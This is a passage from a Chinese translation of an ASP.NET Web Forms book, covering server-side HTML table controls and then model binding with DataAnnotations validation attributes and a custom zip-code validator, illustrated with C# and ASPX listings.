第一种方法是将 `runat` 属性应用于 `table` 元素，但不应用于任何行或单元格。然后，我们可以使用 `HtmlTable` 类来导航表格的结构——无论是查看内容还是进行更改。在清单 33-17 中，您可以看到我们添加到示例项目中的 `SimpleTable.aspx` Web 窗体的内容，以演示此技术。

**清单 33-17**。`SimpleTable.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="SimpleTable.aspx.cs" Inherits="ServerSideHtml.SimpleTable" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        table { border: thin solid black; }
        td, th { padding: 2px 5px; }
        thead > tr { border: solid thin black;}
        td:last-child, th:last-child { text-align: right;}
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <table id="colorTable" runat="server">
                <thead><tr><th>颜色</th><th>数量</th></tr></thead>
                <tbody>
                    <tr><td>红色</td><td>2</td></tr>
                    <tr><td>绿色</td><td>41</td></tr>
                    <tr><td>蓝色</td><td>3</td></tr>
                </tbody>
                <tfoot><tr><th>总计：</th><th>46</th></tr></tfoot>
            </table>
        </div>
        <button type="submit">提交</button>
    </form>
</body>
</html>
```

此 Web 窗体包含一个简单的服务器端 `table` 元素，该元素有五行：一个标题行、一个页脚行和三个正文行。没有任何行或单元格是服务器端元素，但我们仍然可以通过使用 `HtmlTable` 和 `HtmlRow` 控件类定义的属性来导航表格，如清单 33-18 所示，该清单展示了 `SimpleTable.aspx.cs` 代码隐藏文件的内容。

**清单 33-18**。`SimpleTable.aspx.cs` 文件的内容

```csharp
using System;
using System.Diagnostics;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class SimpleTable : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            if (IsPostBack) {
                foreach (HtmlTableRow row in colorTable.Rows) {
                    foreach (HtmlTableCell cell in row.Cells) {
                        if (cell.TagName == "td") {
                            Debug.WriteLine(string.Format("单元格：{0}", cell.InnerText));
                        }
                    }
                }

                HtmlTableCell green = colorTable.Rows[2].Cells[1];
                HtmlTableCell total = colorTable.Rows[4].Cells[1];
                IncrementCellValues(green, total);
            }
        }

        private void IncrementCellValues(params HtmlTableCell[] cells) {
            foreach (HtmlTableCell cell in cells) {
                cell.InnerText = (int.Parse(cell.InnerText) + 1).ToString();
            }
        }
    }
}
```

![image](img/sq.jpg) **提示** 许多 Web 开发人员没有意识到所有 `table` 元素都至少包含一个 `tbody` 元素，这在应用 CSS 选择器时经常导致问题。



HTML 规范要求使用`tbody`元素来包含`table`中的主体行，因此如果源 HTML 中没有`tbody`，浏览器会自动添加一个。结果，像`table > tr`这样的 CSS 选择器将无法按预期工作，因为没有`tr`元素是`table`元素的直接子元素。（再次明确说明：你可能会在 HTML 文档中按这种方式排列元素，但 CSS 是由浏览器应用于它从该 HTML 创建的文档对象模型，而该模型会包含`tbody`元素。）相反，如果你想选择主体行，应使用`tbody > tr`这样的选择器；如果你想选择表中的所有行，则应使用`table tr`（不带`>`字符）。

我们在`Load`事件的处理方法中做了两件事。第一件事是使用`HtmlTable.Rows`和`HtmlTable.Cells`属性来枚举表中每个`HtmlTableCell`对象的内容，也就是我们定义的每个`td`和`th`元素的内容。没有专门的方法来获取单元格的内容，但`HtmlTableCell`类派生自`HtmlContainerControl`，这意味着我们可以使用`InnerText`属性来获取每个单元格包含的文本内容。如果你启动应用程序，请求`SimpleTable.aspx` Web 窗体，并点击`Submit`按钮，你将在 Visual Studio 输出窗口中看到类似于以下的结果：

```
Cell: Red
Cell: 2
Cell: Green
Cell: 41
Cell: Blue
Cell: 3
```

请注意，当我们枚举表格内容时，单元格被划分到`thead`、`tbody`和`tfoot`元素中的情况被忽略了。HTML 控件类会忽略这些元素——如果你尝试对它们应用`runat`属性，将会引发异常。

#### 更改单元格值

我们在`SimpleTable.aspx.cs`代码隐藏文件中执行的另一项操作是递增两个单元格显示的数字值。这是一个相当随意的示例，但它展示了单元格内容是可变的，并且我们可以通过`HtmlTable.Rows`和`HtmlRow.Cells`属性返回的集合中的位置来访问单个单元格，如下所示：

```
...
HtmlTableCell total = colorTable.Rows[4].Cells[1];
...
```

在示例中，我们将这些单元格的内容解析为`int`值，递增它们，然后更新单元格内容。结果是，每次提交表单时，表格中的`Green`值和`Total`都会递增，如图 Figure 33-4 所示。

![9781430242543_Fig33-04.jpg](img/9781430242543_Fig33-04.jpg)

Figure 33-4. 提交表单时修改表格单元格的内容

#### 使用特定的表格元素

前面的示例演示了如何遍历表格包含的元素——虽然这是一种灵活的方法，但有点繁琐，并且需要你提前知道要操作的行和单元格的位置。我们更常用的方法是创建服务器端的`tr`、`th`和`td`元素，并使用添加到代码隐藏类中以表示这些元素的`HtmlTableRow`和`HtmlTableCell`字段直接操作它们。在 Listing 33-19 中，你可以看到我们如何更新`SimpleTable.aspx`文件以创建两个服务器端单元格。

***Listing 33-19***. 在 SimpleTable.aspx.cs 文件中创建服务器端 th 和 td 元素

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="SimpleTable.aspx.cs" Inherits="ServerSideHtml.SimpleTable" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        table { border: thin solid black; }
        td, th { padding: 2px 5px; }
        thead > tr { border: solid thin black;}
        td:last-child, th:last-child { text-align: right;}
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <table id="colorTable" runat="server">
                <thead><tr><th>Color</th><th>Count</th></tr></thead>
                <tbody>
                    <tr><td>Red</td><td>2</td></tr>
                    <tr><td>Green</td><td id="greenCell" runat="server">41</td></tr>
                    <tr><td>Blue</td><td>3</td></tr>
                </tbody>
                <tfoot>
                    <tr><th>Total:</th><th id="totalCell" runat="server">46</th></tr>
                </tfoot>
            </table>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

我们将上一个示例中更新的两个单元格转换为服务器端的`th`和`td`元素。在 Listing 33-20 中，你可以看到我们如何处理为表示这些元素而创建的`HtmlTableCell`对象。

***Listing 33-20***. 直接使用服务器端表格单元格元素

```
using System;
using System.Diagnostics;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class SimpleTable : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                IncrementCellValues(greenCell, totalCell);
            }
        }

        private void IncrementCellValues(params HtmlTableCell[] cells) {
            foreach (HtmlTableCell cell in cells) {
                cell.InnerText = (int.Parse(cell.InnerText) + 1).ToString();
            }
        }
    }
}
```

![image](img/sq.jpg) **提示** 当你将`id`和`runat`属性添加到表格单元格元素时，Visual Studio 可能会报告错误。我们发现，如果你从`table`元素中移除`runat`属性，然后编译项目，Visual Studio 会将所需的字段添加到代码隐藏类中。之后你可以恢复`table`元素上的`runat`属性，尽管在本示例中我们并不依赖它。

我们移除了枚举单元格内容的代码，并更改了对`IncrementCellValues`的调用，以便传入`HtmlTableCell`字段对象，而不是通过位置定位单元格。效果是相同的，但这种方法创建的代码更易于阅读——并且如果 Web 窗体中`table`元素的内容被修改，代码也不太可能出错。

#### 以编程方式创建表格

我们介绍的最后一个与表格相关的技术是以编程方式生成表格——这遵循了我们之前在其他 HTML 控件中看到的相同格式，我们将其包含在内是为了完整性。在 Listing 33-21 中，你可以看到`CreateTable.aspx` Web 窗体的内容。

***Listing 33-21***. CreateTable.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="CreateTable.aspx.cs" Inherits="ServerSideHtml.CreateTable" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        table { border: thin solid black; }
        td, th { padding: 2px 5px; }
        thead > tr { border: solid thin black;}
        td:last-child, th:last-child { text-align: right;}
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <div id="container" runat="server"></div>
</body>
</html>
```

此 Web 窗体包含一个服务器端`div`元素，我们将用它来包含在代码隐藏文件中创建的表格，该代码隐藏文件如 Listing 33-22 所示。



***清单 33-22***. `CreateTable.aspx.cs` 文件的内容

```csharp
using System;
using System.Collections.Generic;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class CreateTable : System.Web.UI.Page {
        private List<string[]> tableRows = new List<string[]> {
            new string[] {"Red", "2"},
            new string[] {"Green", "41"},
            new string[] {"Blue", "3"}
        };

        protected void Page_Load(object sender, EventArgs e) {

            HtmlTable table = new HtmlTable();
            HtmlTableRow headerRow = new HtmlTableRow();
            headerRow.Cells.Add(new HtmlTableCell("th") { InnerText = "Color" });
            headerRow.Cells.Add(new HtmlTableCell("th") { InnerText = "Count" });
            table.Rows.Add(headerRow);

            foreach (string[] data in tableRows) {
                table.Rows.Add(new HtmlTableRow {
                    Cells = {
                        new HtmlTableCell { InnerText = data[0] },
                        new HtmlTableCell { InnerText = data[1] }
                    }
                });
            }

            HtmlTableRow footerRow = new HtmlTableRow();
            footerRow.Cells.Add(new HtmlTableCell("th") { InnerText = "Total" });
            footerRow.Cells.Add(new HtmlTableCell("th") { InnerText = "46" });
            table.Rows.Add(footerRow);

            container.Controls.Add(table);
        }
    }
}
```

`Load` 事件处理方法中的语句重新创建了之前示例中的表格。有几点需要注意——首先，我们无法将行分组到之前示例中使用的 `thead`、`tbody` 和 `tfoot` 元素中，这意味着我们所有的行都将由浏览器分配到 `tbody` 元素中，这可能会影响你的 CSS 选择器。第二点需要注意的是，我们通过 `HtmlTableCell` 类的构造函数来指定所需的表格单元格类型——省略参数则会创建默认的 `td` 元素。

![image](img/sq.jpg) **提示** 我们向你展示了创建行和单元格的不同代码风格，但表格元素的本质意味着，无论采用何种编码风格，以编程方式创建它们都会导致代码复杂。我们很少以这种方式创建表格——你可以在本章末尾的“综合应用”部分看到我们偏好的方法。

### 使用其他元素

其余的 HTML 控件类遵循基本模式，提供映射到元素属性的属性，如表 33-11 所述。我们不打算演示这些元素，因为它们的工作方式完全符合你的预期——定义与元素属性相对应的属性，对于容器元素，则使用 `InnerText` 和 `InnerHtml` 属性来设置元素内容。

表 33-11. 用于表示服务器端 HTML 元素的其余控件类

![image](img/Table33-11.jpg)

表中列出的最后一个元素 `HtmlGenericControl`，用于所有没有专用 `HtmlControl` 实现类的元素，包括新的 HTML5 元素，如 `article` 和 `time`。`TagName` 属性用于确定元素类型——或者在以编程方式创建这些元素的实例时指定元素类型。并非只有新的 HTML5 元素由 `HtmlGenericControl` 类表示——一些众所周知的 HTML4 元素也以这种方式处理，包括我们在本章中一直使用的服务器端 `div` 元素。

![image](img/sq.jpg) **提示** 使用 `HtmlGenericControl` 类时，你需要使用从 `HtmlControl` 基类继承的 `Attributes` 集合来设置属性值，如本章开头所述。

### 综合应用

为了结束本章，我们将向你展示我们通常如何在项目中使用一种我们认为比在代码中创建元素更易于管理和维护的技术，以编程方式创建 `table` 元素。在清单 33-23 中，你可以看到我们如何更新 `CreateTable.aspx` 文件以应用 `Repeater` 控件。我们将在第 36 章中全面描述此控件，但你在许多示例中已经看到过它的使用。

***清单 33-23***. 将 `Repeater` 控件应用于 `CreateTable.aspx` 文件

```aspx-cs
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="CreateTable.aspx.cs" Inherits="ServerSideHtml.CreateTable" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        table { border: thin solid black; }
        td, th { padding: 2px 5px; }
        thead > tr { border: solid thin black;}
        td:last-child, th:last-child { text-align: right;}
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <div id="container" runat="server">
        <table>
            <thead><tr><th>Color</th><th>Count</th></tr></thead>
            <tbody>
                <asp:Repeater SelectMethod="GetRows" ItemType="System.String[]"
                       runat="server">
                    <ItemTemplate>
                        <tr><td><%# Item[0] %></td><td><%# Item[1] %></td></tr>
                    </ItemTemplate>
                </asp:Repeater>
            </tbody>
            <tfoot>
                <tr><th>Total:</th><th>46</th></tr>
            </tfoot>
        </table>
    </div>
</body>
</html>
```

我们将 `table` 的静态部分作为声明性标记包含在内，并使用 `Repeater` 控件生成 `tbody` 行。行的详细信息通过一个名为 `GetRows` 的代码隐藏方法获取，你可以在清单 33-24 中看到其实现。

***清单 33-24***. 更新 `CreateTable.aspx.cs` 文件以支持 `Repeater` 控件

```csharp
using System;
using System.Collections.Generic;
using System.Web.UI.HtmlControls;

namespace ServerSideHtml {
    public partial class CreateTable : System.Web.UI.Page {
        private List<string[]> tableRows = new List<string[]> {
            new string[] {"Red", "2"},
            new string[] {"Green", "41"},
            new string[] {"Blue", "3"}
        };

        public IEnumerable<string[]> GetRows() {
            return tableRows;
        }
    }
}
```

这种技术将创建 `table` 的复杂性转移到了 ASPX 文件中，我们喜欢这样做，因为我们认为它更易于阅读。我们也喜欢这种方法，因为它允许我们应用 `thead`、`tbody` 和 `tfoot` 元素——我们意识到这些不是最常用的元素，但我们喜欢它们，因为它们让我们能够精细地控制如何将 CSS 应用于表格。

### 总结

在本章中，我们向你展示了 ASP.NET Framework 如何使用 HTML 控件类来表示服务器端 HTML 元素。这种控件简单、易用，并处理了一些基本功能（如表单数据持久化），否则这些功能需要手动干预。在第 34 章中，我们将注意力转向 ASP.NET 4.5 中的一个新特性，称为*模型绑定*。

# 第 34 章

![image](img/frontdot.jpg)

# 模型绑定

在本章中，我们将介绍*模型绑定*，这是 ASP.NET 4.5 中 Web Forms 的主要新增功能之一。模型绑定简化了创建用于表示 Web 应用程序中业务对象的类实例的过程，是减少错误和简化代码隐藏类的强大工具。它与*数据绑定*密切相关，我们将在第 35 章中描述数据绑定。



### 准备示例项目

在本章中，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 项目模板创建了一个名为 `Binding` 的新项目。我们首先创建了一个名为 `Models` 的文件夹；正如我们在第 6 章中所述，这是存放表示数据模型对象的类的常规位置。我们添加了一个名为 `Person.cs` 的类文件，并用它来定义您可以在清单 34-1 中看到的模型类。

**清单 34-1.** `Models/Person.cs` 文件的内容

```
namespace Binding.Models {
    public class Person {
        public string Name { get; set; }
        public int Age { get; set; }
        public string Cell { get; set; }
        public string Zip { get; set; }
    }
}
```

`Person` 类是一个典型（尽管简单）的模型类。在 ASP.NET Framework 应用程序中，最常见的活动之一是从表单数据创建模型类的实例，以便对它们执行操作，并在此过程中改变应用程序的状态。对于我们在第 1 部分中构建的 SportsStore 应用程序，我们有 `Product`、`Order` 和 `Cart` 模型类，并且我们创建了使用表单数据来创建和填充其实例的 Web 表单。

模型对象通常表示数据库中的行，SportsStore 应用程序中的 `Product` 类就是这种情况，但它们也可以用于跟踪应用程序中的进度，这就是我们在用户购买 SportsStore 产品并结账时使用 `Cart` 和 `Order` 类的目的。

在本章中，我们将使用 `Person` 模型类来做一些更简单的事情——我们将收集表单输入来填充一个 `Person` 对象，然后显示输入的属性值。这将使我们能够描述模型绑定功能，这也是本章的重点。为此，我们向项目添加了一个名为 `Default.aspx` 的 Web 表单，您可以在清单 34-2 中看到其内容。

**清单 34-2.** `Default.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Models.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        label {display: inline-block;width: 100px;text-align: right; margin: 5px;}
        div.panel {float: left;margin-left: 10px;}
        div.panel label { text-align: right;}
    </style>
</head>
<body>
    <div class="panel">
        <form id="form1" runat="server">
            <div><label>您的姓名：</label><input id="name" runat="server" /></div>
            <div><label>您的年龄：</label><input id="age" runat="server" /></div>
            <div><label>您的手机号：</label><input id="cell" runat="server" /></div>
            <div><label>您的邮编：</label><input id="zip" runat="server"/></div>
            <button type="submit">提交</button>
        </form>
    </div>
    <div class="panel">
        <div><label>您的姓名：</label><span id="sname" runat="server" /></div>
        <div><label>您的年龄：</label><span id="sage" runat="server" /></div>
        <div><label>您的手机号：</label><span id="scell" runat="server" /></div>
        <div><label>您的邮编：</label><span id="szip" runat="server"/></div>
    </div>
</body>
</html>
```

这个 Web 表单包含一组服务器端 `input` 元素，我们用它来收集 `Person` 属性的值，以及一组对应的服务器端 `span` 元素来显示这些值。

![image](img/sq.jpg) **提示** 我们在 `Default.aspx` 文件中使用服务器端元素有两个原因，这两个原因与模型绑定无关。

输入到服务器端 `input` 元素中的值将由 HTML 控件保留，这使得修改某个值变得更加容易，而无需每次都输入一整套输入。我们使用服务器端 `span` 元素，以便能够通过代码隐藏文件中的 `InnerText` 属性来设置其内容。这两种技术都在第 33 章中进行了描述。

在清单 34-3 中，您可以看到 `Default.aspx.cs` 代码隐藏文件的内容，我们在其中定义了方法，用于从 `input` 元素填充 `Person` 对象，并使用 `.aspx` 文件中的 `span` 元素来显示它。

**清单 34-3.** `Default.aspx.cs` 文件的内容

```
using System;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                DisplayPerson(GetPerson());
            }
        }

        protected Person GetPerson() {
            Person model = new Person();
            model.Name = Request.Form["name"];
            model.Age = int.Parse(Request.Form["age"]);
            model.Cell = Request.Form["cell"];
            model.Zip = Request.Form["zip"];
            return model;
        }

        protected void DisplayPerson(Person person) {
            sname.InnerText = person.Name;
            sage.InnerText = person.Age.ToString();
            scell.InnerText = person.Cell;
            szip.InnerText = person.Zip;
        }
    }
}
```

`GetPerson` 方法使用通过 `HttpRequest.Form` 集合获取的表单中提供的数据，创建并设置 `Person` 对象的属性。`DisplayPerson` 方法接受一个 `Person` 参数，并使用服务器端 `span` 元素来显示属性值。我们通过调用这两个方法来处理 `Load` 事件，以便在请求是回发时，在 `span` 元素中显示表单值。

您可以通过启动应用程序来测试这个 Web 表单——`Default.aspx` Web 表单将作为默认文档被请求（如第 22 章所述）。在表单字段中输入数据，然后单击“提交”按钮。表单将被提交到服务器，您输入的详细信息将显示在 `span` 元素中，如图 34-1 所示。

![9781430242543_Fig34-01.jpg](img/9781430242543_Fig34-01.jpg)

图 34-1. 显示表单数据值

### 理解问题

理解模型绑定的最佳方式是理解它所要解决的问题：正确处理和验证用户输入的复杂性，以确保我们用于填充模型对象的值是合理且恰当的。例如，我们将查看 `Person.Name` 和 `Person.Age` 属性，以及我们需要采取的步骤，以确保用户为它们提供了有效的值。对于 `Name` 属性，我们将检查以下内容：

*   用户已提供一个值（而不是将表单字段留空）。
*   该值仅包含字符 A–Z 和空格。
*   该值的长度在 3 到 20 个字符之间。

![image](img/sq.jpg) **警告** 在设置示例以强调模型绑定功能的工作方式时，我们限制了 `Name` 属性接受的字符范围和数量。在实际项目中，您不能应用此类限制——姓名的表达方式和所需字符存在巨大的文化差异。您不能假设所有用户都与您有相同类型的姓名，即使这样做会使编程任务更简单。您可以阅读一篇关于程序员对姓名所做假设的有用文章，网址为：`www.kalzumeus.`



`com/2010/06/17/falsehoods-programmers-believe-about-names`。我们需要检查 `Age` 属性的以下内容：

- 用户已提供一个值（而非将表单字段留空）。
- 该值可以转换为 `int` 类型。
- 该值代表一个年龄（例如，假设在 5 到 100 之间）。

这些约束并不复杂，但我们需要逐一检查，并在未获得合适值时报告错误。在代码清单 34-4 中，我们更新了 `Default.aspx.cs` 代码隐藏文件中定义的 `GetPerson` 方法，以检查我们为 `age` 字段接收到的值。

***代码清单 34-4***。在 `Default.aspx.cs` 文件中检查有效值

```
using System;
using System.Text.RegularExpressions;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                DisplayPerson(GetPerson());
            }
        }

        protected Person GetPerson() {
            Person model = new Person();
            string nameFormValue = Request.Form["name"];
            if (nameFormValue == null || nameFormValue == String.Empty) {
                throw new FormatException("请提供您的姓名");
            } else if (nameFormValue.Length < 3 || nameFormValue.Length > 20) {
                throw new FormatException("您的姓名长度必须在 3-20 个字符之间");
            } else if (!Regex.IsMatch(nameFormValue, @"^[A-Za-z\s]+$")) {
                throw new FormatException("您的姓名只能包含字母和空格");
            } else {
                model.Name = nameFormValue;
            }
            string ageFormValue = Request.Form["age"];
            if (ageFormValue == null || ageFormValue == String.Empty) {
                throw new FormatException("请提供您的年龄");
            } else {
                int ageValue;
                if (!int.TryParse(ageFormValue, out ageValue)) {
                    throw new FormatException("请以年为单位提供您的年龄");
                } else {
                    if (ageValue < 5 || ageValue > 100) {
                        throw new FormatException("请提供介于 5 到 100 之间的年龄");
                    } else {
                        model.Age = ageValue;
                    }
                }
            }
            model.Cell = Request.Form["cell"];
            model.Zip = Request.Form["zip"];
            return model;
        }

        protected void DisplayPerson(Person person) {
            sname.InnerText = person.Name;
            sage.InnerText = person.Age.ToString();
            scell.InnerText = person.Cell;
            szip.InnerText = person.Zip;
        }
    }
}
```

我们从表单中获取值，并对其进行一系列检查——确保没有 `null` 值（表示表单中不包含该字段的值）和空字符串（表示用户未提供值）。我们检查字符数量是否正确、字符类型是否正确、能否将值解析为属性类型、值是否在指定范围内等等。如果任何检查失败，我们会抛出一个 `FormatException`——这将触发默认的错误处理（如果调试器正在运行，则会中断调试），我们可以通过应用第 21 章中描述的技术来自定义此处理，向用户呈现有用的反馈。

如代码清单 34-4 所示，验证用户输入并不难——但需要一些细心，而且我们最终得到的代码冗长、难以阅读且难以维护。我们花了超过 20 行代码来处理两个具有简单约束的属性——在实际项目中，验证表单输入所需的代码很容易失控。

您可以通过启动应用程序并在不向字段中输入任何数据的情况下单击“提交”按钮来测试验证代码。如果您使用 Visual Studio 调试器启动了应用程序，调试器将在代码隐藏类中抛出 `FormatException` 的位置中断。按 F5 将恢复应用程序的执行并显示默认错误页面。

### 应用模型绑定

模型绑定解决的基本问题是处理和验证用户数据的代码的冗长和脆弱性。我们首先要做的是应用模型绑定来自动化获取表单值并使用它们填充 `Person` 对象属性的过程。您可以在代码清单 34-5 中看到我们是如何做到这一点的，该清单显示了对 `Default.aspx.cs` 文件所做的更改。

***代码清单 34-5***。将模型绑定应用于 `Default.aspx.cs` 文件

```
using System;
using System.Text.RegularExpressions;
using System.Web.ModelBinding;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                DisplayPerson(GetPerson());
            }
        }

        protected Person GetPerson() {
            Person model = new Person();
            IValueProvider provider =
                new FormValueProvider(ModelBindingExecutionContext);
            if (TryUpdateModel<Person>(model, provider)) {
                return model;
            } else {
                throw new FormatException("无法进行模型绑定");
            }
        }

        protected void DisplayPerson(Person person) {
            sname.InnerText = person.Name;
            sage.InnerText = person.Age.ToString();
            scell.InnerText = person.Cell;
            szip.InnerText = person.Zip;
        }
    }
}
```

这是一个基本模型绑定的示例，它包含两个步骤——创建值提供程序和更新模型对象。第一步，创建值提供程序，指定模型属性的值将来自何处。值提供程序是 `System.Web.ModelBinding.IValueProvider` 接口的实现，我们在此示例中使用的类是 `FormValueProvider`，它从表单数据中获取值。（我们将在本章后面向您展示一些其他提供程序实现。）`FormValueProvider` 类的构造函数参数是 `ModelBindingExecutionContext` 类的一个实例，它提供对请求上下文的访问——我们通过 `Page.ModelBindingExceptionContext` 属性获取此类的实例。繁重的工作由强类型的 `TryUpdateModel<T>` 方法完成，其中 `T` 是我们想要使用来自提供程序的值进行更新的模型类型。对于我们的示例，`T` 是 `Person`，这导致了清单中的以下语句：

```
... if (TryUpdateModel<Person>(model, provider)) { ...
```

`TryUpdateModel<T>` 方法查看模型类定义的每个属性，并尝试从 `IValueProvider` 实现中获取相应的值。当我们使用 `FormValueProvider` 类时，这意味着名为 `Name` 或 `Age` 的属性会映射到名为 `name` 或 `age` 的表单值（映射不区分大小写）。模型绑定过程使用 `System.ComponentModel.TypeConverter` 类将表单值转换为模型属性的正确类型。

`TryUpdateModel<T>` 方法返回一个 `bool` 值，指示模型对象是否已成功更新——对于此示例，值为 `true` 表示表单中的数据已应用于模型对象。值为 `false` 表示至少出现了一个问题。在清单中，我们通过抛出 `FormatException` 来处理 `false` 值，但我们将在本章后面向您展示如何正确处理绑定错误。



![image](img/sq.jpg) **提示** 默认情况下，模型绑定过程仅在模型属性与提供程序中的值存在重叠时运行。这意味着，没有数据值的模型属性将不会被更新，而与模型属性不对应的值则会被忽略。你可以通过应用模型验证来改变这一行为，我们稍后将对此进行说明。

你可以通过启动应用程序并在 `Default.aspx` Web 窗体的表单字段中输入值，来观察模型绑定过程的工作情况。对于更新 `Name`、`Cell` 和 `Zip` 模型属性的字段，你可以输入任意值（或留空）。在更新 `Age` 模型属性的字段中，请务必输入一个可以转换为 `int` 的值，因为模型绑定执行的自动类型转换会设置属性值，如果表单值无法解析，将导致 `TryUpdateModel<T>()` 方法返回 `false`。

### 应用模型验证特性

应用 `TryUpdateModel<T>()` 方法整理了 `Default.aspx.cs` 文件中的 `GetPerson` 代码，但它也移除了我们为确保收到有用值而设置的所有检查。应用模型绑定的第二阶段是恢复验证检查，我们通过将 `System.ComponentModel.DataAnnotations` 命名空间中的特性应用于模型对象来实现。你可以在清单 34-6 中看到我们如何将特性应用于 `Person` 类。

***清单 34-6***. 在 `Models/Person.cs` 文件中应用验证特性

```
using System.ComponentModel.DataAnnotations;

namespace Binding.Models {
    public class Person {
        [Required(ErrorMessage="你必须输入姓名")]
        [StringLength(20, MinimumLength=3, ErrorMessage="姓名长度为 3-20 个字符")]
        [RegularExpression(@"^[A-Za-z\s]+$", ErrorMessage="姓名只能包含字母字符")]
        public string Name { get; set; }

        [Required(ErrorMessage="你必须输入年龄")]
        [Range(5, 100, ErrorMessage="年龄范围为 5-100")]
        public int Age { get; set; }

        public string Cell { get; set; }
        public string Zip { get; set; }
    }
}
```

我们将特性应用于模型对象定义的属性，以强制执行我们的验证策略。ASP.NET 包含许多不同的验证属性，我们在表 34-1 中进行了描述。

表 34-1. Web 窗体中使用的代码片段类型

| 名称 | 描述 |
| --- | --- |
| `Compare` | 要求值与另一个属性匹配，该属性的名称指定为构造函数参数。此特性通常用于确保两个密码字段包含相同的值。 |
| `Range` | 要求值落在给定的范围内，该范围表示为构造函数参数。有适用于 `double` 和 `int` 值的构造函数版本，以及一个允许使用不同类型的版本。此特性具有强制执行基本类型检查的效果，如果值无法解析为执行范围检查所需的类型，则会报告验证错误。 |
| `RegularExpression` | 要求值与指定为其构造函数参数的正则表达式匹配。 |
| `Required` | 要求用户提供一个值。此特性定义了 `AllowEmptyStrings` 属性，该属性指定是否接受空字符串，允许你的代码区分不包含值的表单和包含空字符串值的表单。`AllowEmptyStrings` 属性的默认值为 `false`。 |
| `StringLength` | 要求值中的字符数落在某个范围内。最大可接受长度使用构造函数参数指定，（可选的）最小长度使用 `MinimumLength` 属性指定。你可以在清单 34-6 中看到同时指定这两个属性的示例。 |
| `CustomValidation` | 提供自定义验证的方法，如“使用自定义验证方法”中所示。 |

使用该表，你可以看到我们使用 `Required`、`StringLength`、`RegularExpression` 和 `Range` 特性实现了验证策略。与在 Web 窗体或控件类中实现验证检查相比，这是一种更简洁、更易于管理的方法。

![image](img/sq.jpg) **提示** 使用验证特性的另一个好处是，它们应用于模型类，这会影响对该类执行模型绑定的所有 Web 窗体和控件。这些特性允许在应用程序中仅在一个位置指定验证，并且对特性的更改会更新该模型类在所有位置的验证策略。

当值不满足指定条件时，验证特性会报告错误——我们稍后将向你展示如何访问这些错误。每个特性都有一个默认消息，但这些消息相当通用，我们建议你使用 `ErrorMessage` 属性覆盖它们，就像我们在清单中所做的那样。

### 使用自定义验证方法

验证特性并不总能完全满足你的需求，但你可以通过应用 `CustomValidation` 特性来扩展验证过程，该特性允许定义自定义验证方法并将其应用于数据值。为了演示其工作原理，我们在示例项目中添加了一个名为 `CustomChecks.cs` 的类文件，此类的内容如清单 34-7 所示。

***清单 34-7***. `CustomChecks.cs` 文件的内容

```
using System.ComponentModel.DataAnnotations;

namespace Binding {
    public class CustomChecks {
        public static ValidationResult CheckZip(string zipCode) {
            return zipCode != null && zipCode.ToLower().StartsWith("ny") ?
                ValidationResult.Success : new ValidationResult("请输入一个纽约州的邮政编码");
        }
    }
}
```

`CustomChecks` 类包含一个名为 `CheckZip` 的方法，我们稍后将其应用于 `Person` 类的 `Zip` 属性。自定义验证方法必须是 `static` 的，必须接受一个要验证的参数，并且必须返回一个 `ValidationResult` 对象。

`ValidationResult` 对象定义在 `System.ComponentModel.DataAnnotations` 命名空间中。为了指示验证成功，我们使用静态的 `ValidationResult.Success` 属性；对于错误，我们必须创建 `ValidationResult` 类的新实例，并将错误消息作为构造函数参数传入。

`CheckZip` 方法接受一个 `string` 参数，但我们也可以指定其他类型，在这种情况下会尝试进行类型转换。我们正在验证邮政编码，它自然表示为 `string` 值。我们的验证很简单，只检查是否存在值以及该值是否以 `NY` 开头——当然，这不是对有效 `NY` 邮政编码的完整检查，但它让我们能够演示验证的可扩展性，并且在清单 34-8 中，你可以看到我们如何将自定义验证应用于 `Person` 模型类。

***清单 34-8***. 在 `Models/Person.cs` 文件中应用自定义验证

```
using System.ComponentModel.DataAnnotations;

namespace Binding.
```



```csharp
Models {
    public class Person {
        [Required(ErrorMessage="您必须输入姓名")]
        [StringLength(20, MinimumLength=3, ErrorMessage="姓名长度为 3-20 个字符")]
        [RegularExpression(@"^[A-Za-z\s]+$", ErrorMessage="姓名只能包含字母字符")]
        public string Name { get; set; }

        [Required(ErrorMessage="您必须输入年龄")]
        [Range(5, 100, ErrorMessage="年龄范围为 5-100")]
        public int Age { get; set; }

        public string Cell { get; set; }

        [CustomValidation(typeof(Binding.CustomChecks), "CheckZip")]
        public string Zip { get; set; }
    }
}
```

